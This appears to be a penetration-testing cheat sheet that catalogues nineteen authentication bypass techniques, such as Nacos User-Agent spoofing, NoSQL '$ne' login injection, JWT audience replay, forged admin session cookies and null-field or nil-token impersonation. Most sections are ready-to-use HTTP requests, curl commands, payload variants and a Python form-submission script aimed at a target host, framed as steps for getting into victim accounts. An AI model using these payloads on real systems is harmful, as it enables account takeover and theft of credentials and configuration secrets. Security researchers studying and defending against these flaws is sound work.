# Miscellaneous Authentication Bypass Techniques

Collection of unusual and logic-based authentication bypass techniques that automated scanners typically miss. Each exploits distinct class of backend flaw: missing field enforcement, header-based bypass, type confusion, protocol-level auth sharing, and cookie structure reverse-engineering.

---

## 1. Nacos User-Agent Header Authentication Bypass

Nacos trusts `User-Agent: Nacos-Server` header as authentication signal, bypassing access controls entirely.

```http
GET /nacos/v1/auth/users?pageNo=1&pageSize=9&search=accurate HTTP/1.1
Host: target.example.com
User-Agent: Nacos-Server
```

No credentials required. Request processed as internal Nacos service.

**Impact:** Full access to Nacos dashboard, service registry (all internal microservice addresses/ports), configuration files (DB credentials, API keys), ability to modify service configurations in production.

**Testing:**
1. Identify Nacos instances — common paths: `/nacos`, `/nacos/index.html`
2. Send above request w/ spoofed User-Agent
3. Also test default credentials (`nacos`/`nacos`) on unpatched instances

---

## 2. Refresh Token Endpoint Missing Authorization Check

Token refresh endpoints accepting `username` parameter in body may not enforce `Authorization` header — removing it allows generating valid tokens for arbitrary users.

```http
POST /refresh/tokenlogin HTTP/1.1
Host: target.example.com
Content-Type: application/json

{"username": "victim@example.com"}
```

No `Authorization: Bearer <token>` header sent. Server returns valid Bearer token for specified username.

```bash
curl -s -X POST https://target.example.com/refresh/tokenlogin \
  -H "Content-Type: application/json" \
  -d '{"username":"victim@example.com"}'
```

**Common paths:** `/refresh`, `/token/refresh`, `/api/auth/refresh`, `/refresh/tokenlogin`

---

## 3. JSON NoSQL Injection in Login (`{"$ne": null}`)

Login endpoints accepting JSON bodies + passing credentials directly to NoSQL query (MongoDB) may be injectable if special operators unsanitized.

```http
POST /api/login HTTP/1.1
Host: target.example.com
Content-Type: application/json

{"username": "admin", "password": {"$ne": null}}
```

`$ne: null` matches any non-null value, bypassing password verification.

```json
{"username": "admin", "password": {"$gt": ""}}
{"username": {"$ne": "x"}, "password": {"$ne": "x"}}
{"username": "admin", "password": {"$regex": ".*"}}
```

---

## 4. HTTP Method Override to Bypass Endpoint Authorization

Some endpoints enforce authorization differently depending on HTTP method. Overriding method via header or query parameter can reach protected functionality.

```http
POST /admin/disable-2fa HTTP/1.1
Host: target.example.com
X-HTTP-Method-Override: GET
```

```
GET /admin/disable-2fa?_method=POST HTTP/1.1
```

| Vector | Example |
|--------|---------|
| `X-HTTP-Method-Override` | `X-HTTP-Method-Override: GET` |
| `X-Method-Override` | `X-Method-Override: DELETE` |
| `_method` query param | `?_method=PUT` |
| `method` form field | `<input name="_method" value="DELETE">` |

---

## 5. Liferay Portlet Direct Access via `p_p_id` Parameter

Liferay CMS exposes portlets via `p_p_id` URL parameter. Numeric portlet IDs can be iterated to access portlets not linked from login page.

```
https://target.example.com/web/guest/home?p_p_id=58
```

| ID | Portlet |
|----|---------|
| 58 | Create Account |
| 82 | Login |
| 3 | Hello World (test) |

```bash
# Enumerate portlet IDs (1-200 range)
for i in $(seq 1 200); do
  curl -s "https://target.example.com/web/guest/home?p_p_id=$i" -o /dev/null -w "$i: %{http_code}\n"
done
```

---

## 6. JWT Missing Audience (`aud`) Validation — Any Microsoft-Signed Token Accepted

Apps using Microsoft SSO for JWT validation may only verify token signature, not `aud` (audience) claim. Any valid Microsoft-issued JWT — including example tokens from Microsoft's documentation — is accepted.

```http
GET /internal/api/endpoint HTTP/1.1
Host: target.example.com
Authorization: Bearer eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiIsIng1dCI6...
```

```bash
# Decode JWT payload
echo "eyJ..." | cut -d. -f2 | base64 -d | python3 -m json.tool | grep -E '"aud"|"iss"'
# If aud is generic (e.g., 00000002-0000-0000-c000-000000000000), test w/ sample tokens
```

---

## 7. XML Authentication Type Attribute Set to Null/Zero

Apps using XML-based authentication w/ `type` attribute on credential field may bypass password verification when `type` is set to `0` (null) w/ empty credential value.

**Original (base64-decoded):**
```xml
<request>
    <alias>username</alias>
    <scode type="2">MD5_HASH_HERE</scode>
</request>
```

**Bypass:**
```xml
<request>
    <alias>target_username</alias>
    <scode type="0"></scode>
</request>
```

Re-encode to base64 and send as request body. Also test `type="null"`, `type=""`, and removal of `type` attribute entirely.

---

## 8. HTTP Response Code 302 → 200 Manipulation (Response Body Leak)

When server renders full authenticated page in response body before issuing 302 redirect, changing status code to 200 bypasses redirect-based authentication gate.

**Caido Match & Replace Rules:**
```
Match type: Response header
Match: HTTP/1.1 302 Found
Replace: HTTP/1.1 200 OK

Match type: Response header
Match: Location: https://login.microsoftonline.com/
Replace: (leave empty)
```

```bash
# Check if 302 response contains substantive body content
curl -s -o response.html -w "%{http_code} %{size_download}" https://target.example.com/protected-path
# If size_download > 1000 bytes and http_code is 302, likely vulnerable
```

---

## 9. Unverified Email Change — Session Bound to Mutable Email

When sessions are keyed to email address rather than immutable user ID, and email changes require no ownership verification, attacker can pre-claim victim's email and inherit their session.

**Attack flow:**
1. Attacker registers account (e.g., via OAuth)
2. Attacker changes email to victim's email (not yet registered on platform)
3. System accepts change w/o verification email
4. Victim registers using their email
5. Attacker's session (keyed to email) now maps to victim's new account

**Key indicators:**
- Email changes accepted w/o verification link/code to new address
- Sessions survive email address changes w/o invalidation
- User accounts keyed by email rather than immutable internal ID
- No password re-authentication gate on email change

---

## 10. HTTP/2 Multiplexed Connection Auth Context Sharing (NTLM/Negotiate)

libcurl stores NTLM/Negotiate auth state on shared connection object (`connectdata`) rather than per-stream. With HTTP/2 multiplexing, multiple Easy Handles share one connection — unauthenticated stream can inherit auth context of authenticated stream.

- `conn->ntlm` and `conn->negotiate` structs attached to `connectdata`
- HTTP/2: N streams per connection, all share same auth state
- When Handle A authenticates, `conn->ntlm.state = AUTHENTICATED`
- Handle B added to same multi handle inherits state + receives 200 OK w/o credentials

**Relevance:** Applications using libcurl multi interface w/ HTTP/2 and NTLM/Negotiate; proxy/middleware pooling HTTP/2 connections across users; microservice architectures w/ shared HTTP clients.

---

## 11. Rails UJS `data-method="post"` Gadget for CSRF-Style OAuth Linking

Rails applications w/ UJS treat anchor tags w/ `data-method="post"` as POST requests. In pre-verification account flows, attacker can inject such link to trigger OAuth account linking POST without form.

```html
<a href="/accounts/{victim_account_id}/external-login/1" data-method="post">Connect to Google</a>
```

**Attack flow:**
1. Register new account w/ victim's email (before verification)
2. Use browser console or self-XSS to inject OAuth link w/ `data-method="post"`
3. Click link — Rails UJS fires POST to external-login endpoint
4. Link attacker's Google/social account to pre-verification account
5. When victim eventually verifies, attacker retains persistent OAuth access

---

## 12. Invite Key / Token Exposed in API Response Body

Invite management APIs returning full invite URLs or raw invite tokens to sender allow bypassing email verification for invited users.

```http
GET /rest/v1.1/sites/{siteId}/invites?http_envelope=1&status=all&number=100 HTTP/1.1
Host: target.example.com
Authorization: Bearer <inviter_token>
```

Response includes `invite_key` or full invite URLs for all pending invitations. Use link to register w/o email access.

---

## 13. Client-Side Auth via Hidden Form Field (Government / Legacy Systems)

Authorization enforced purely client-side via hidden form fields.

```javascript
// In browser developer console before submitting login form:
document.forms[0].scSelCen.value = "admin"
```

**Common hidden field names:** `scSelCen`, `role`, `access_level`, `user_type`, `privilege`, `group`, `isAdmin`

**Testing:**
1. DevTools > Elements; search for `<input type="hidden"`
2. Modify values to `admin`, `superuser`, `root`, `1`, `true`
3. Submit form + check for elevated access

---

## 14. ASP.NET ViewState Enumeration — Hidden State in Form Submissions

ASP.NET WebForms carry stateful hidden fields (`__VIEWSTATE`, `__VIEWSTATEGENERATOR`, `__EVENTVALIDATION`) that must be harvested from each response before POST submissions.

```python
import requests
from bs4 import BeautifulSoup

session = requests.Session()
resp = session.get("https://target.example.com/PKI/PassReset.aspx", verify=False)
soup = BeautifulSoup(resp.text, "html.parser")

data = {
    "__VIEWSTATE": soup.find("input", {"name": "__VIEWSTATE"})["value"],
    "__VIEWSTATEGENERATOR": soup.find("input", {"name": "__VIEWSTATEGENERATOR"})["value"],
    "__EVENTVALIDATION": soup.find("input", {"name": "__EVENTVALIDATION"})["value"],
    "ctl00$cphPage$txtTargetField": "PAYLOAD",
    "ctl00$phPage$txtSecondary": "DUMMY",
}

resp = session.post("https://target.example.com/PKI/PassReset.aspx", data=data, verify=False)
```

**Notes:** Extract ViewState before every POST (values change per response); use distinct error messages as enumeration oracles.

---

## 15. Email Bot Auto-Click Verification Bypass

Enterprise email security gateways (Proofpoint, Mimecast, Symantec, Microsoft Defender Safe Links) automatically fetch all URLs in incoming emails. If email verification triggered by bare HTTP GET, security bot verifies email w/o human action.

**Attack flow:**
1. Register account w/ attacker's email
2. Change account email to corporate address at organization known to use link-scanning bots
3. Verification email sent to corporate address
4. Organization's scanning bot fetches verification URL
5. Platform marks corporate email as verified — no real owner action required

**Detection:** Verification event immediately follows email delivery (seconds); non-human User-Agent in verification request.

**Remediation:** Require secondary action after page load (CSRF token via POST); gate verification on rendered page click, not URL fetch.

---

## 16. Cookie Encoding Reverse-Engineering → Admin Cookie Crafting (UTF-16LE)

Session cookies embedding username in simple, reversible encoding (e.g., UTF-16LE) w/o cryptographic integrity protection can be reverse-engineered by creating multiple test accounts and comparing cookie bytes.

**Step 1: Compare cookies across accounts:**
```
Account "test1":  010243E8A7DE54B7D908...0005 7400 6500 7300 7400 3100 00012F00FF
Account "test2":  010284E4333B55B7D908...0005 7400 6500 7300 7400 3200 00012F00FF
```

**Step 2: Map character encoding (UTF-16LE):**
```
a = 6100,  d = 6400,  i = 6900,  m = 6D00,  n = 6E00
t = 7400,  e = 6500,  s = 7300,  1 = 3100,  2 = 3200
```

Cookie structure: `[2-byte prefix][~16-byte session][1-byte length][encoded username][4-byte suffix]`

**Step 3: Construct Admin Cookie:**
```
"admin" = 6100 6400 6D00 6900 6E00  (5 chars, length byte = 05)

Crafted cookie:
0102 [session bytes] 0005 6100 6400 6D00 6900 6E00 00012F00FF
```

**Step 4: Test Prefix Byte Variations:**
```
# If 0102 returns error, try 0100:
0100 [session bytes] 0005 6100 6400 6D00 6900 6E00 00012F00FF
# 0102 vs 0100 may indicate role/privilege flag byte
```

**Key indicators:** Cookie length scales w/ username length; `.NET` applications (`X-Powered-By: ASP.NET`).

---

## 17. Empty / Null / Omitted Field Authentication Bypass

Multi-field authentication forms (email + name, email + phone, email + company) may bypass secondary field validation when submitted as empty, null, or omitted.

```http
# Bypass Variant 1 — Empty String
{"email": "victim@example.com", "name": ""}

# Bypass Variant 2 — Omit Field Entirely
{"email": "victim@example.com"}

# Bypass Variant 3 — Null Value
{"email": "victim@example.com", "name": null}

# Bypass Variant 4 — Bot Key Nil Match (Split-Based Token Parsing)
# Crafted key: {user_id}-  (empty right-hand side produces nil token)
POST /rooms/2/2-/messages
# Server splits "2-" → bot_id=2, bot_token=nil
# Query: find_by(id: 2, bot_token: nil) → matches regular users with nil bot_token
```

Test credentials: `{id}-`, `{id}-null`, `{id}-undefined`

**Vulnerable code patterns:**
```javascript
if (!name || user.name == name) { grantAccess(); }  // empty string bypass
// WHERE email = ? AND name = ?  — NULL matches records w/ empty name field
// active.find_by(id: bot_id, bot_token: bot_token)  — nil matches NULL
```

---

## 18. Bot Authentication Nil-Match User Impersonation

Auth systems parsing composite keys by splitting on delimiter (e.g., `-`) produce `nil`/`null` for empty segments. If regular user accounts share same default `nil` value for token field, nil-match query authenticates as those users.

```ruby
def authenticate_bot(bot_key)
  bot_id, bot_token = bot_key.split("-")
  active.find_by(id: bot_id, bot_token: bot_token)
end
# When bot_key = "2-": bot_token = nil → matches regular users with nil bot_token
```

Test: `{user_id}-`, `{id}-null`, `{id}-undefined`, `{id}-0`

---

## 19. Signup Email Substitution — Provisioning Endpoint Bypass

When signup flow uses separate backend provisioning endpoint from initial form, and provisioning endpoint doesn't re-validate email ownership, changing `EmailAddress` parameter in provisioning request creates account under any email.

```http
POST /signup/provisionuser HTTP/1.1
Host: target.example.com
Content-Type: application/x-www-form-urlencoded

FirstName=Attacker&LastName=Name&EmailAddress=victim@example.com&Password=...
```

---

## Summary Table

| Technique | Primary Vector | Auth Layer Bypassed |
|-----------|---------------|---------------------|
| Nacos User-Agent bypass | Header spoofing | Service authentication |
| Refresh token missing auth | Missing header check | Token issuance |
| JSON NoSQL `$ne` injection | Operator injection | Password verification |
| HTTP method override | Override header/param | Endpoint authorization |
| Liferay portlet direct access | URL parameter | UI-based access control |
| JWT missing `aud` validation | Sample token replay | Token audience check |
| XML auth `type=0` | Attribute manipulation | Credential verification |
| 302→200 response manipulation | Proxy interception | Redirect-based auth gate |
| Unverified email change / session key | Pre-registration | Session-email binding |
| HTTP/2 auth context sharing | Protocol-level | Per-stream isolation |
| Rails UJS `data-method` gadget | Client-side POST trick | Pre-verification OAuth flow |
| Invite key in API response | Response body leak | Email verification |
| Hidden form field manipulation | Client-side modification | Client-side auth control |
| ASP.NET ViewState enumeration | Stateful form abuse | Rate limiting / oracle |
| Email bot auto-click verification | Security scanner side-effect | Email ownership verification |
| Cookie encoding reverse-engineering | Weak encoding | Session integrity |
| Empty/null field bypass | Omitted parameter | Secondary field validation |
| Bot nil-match impersonation | Nil/null equivalence | Token field lookup |
| Signup email substitution | Parameter tampering | Provisioning email validation |
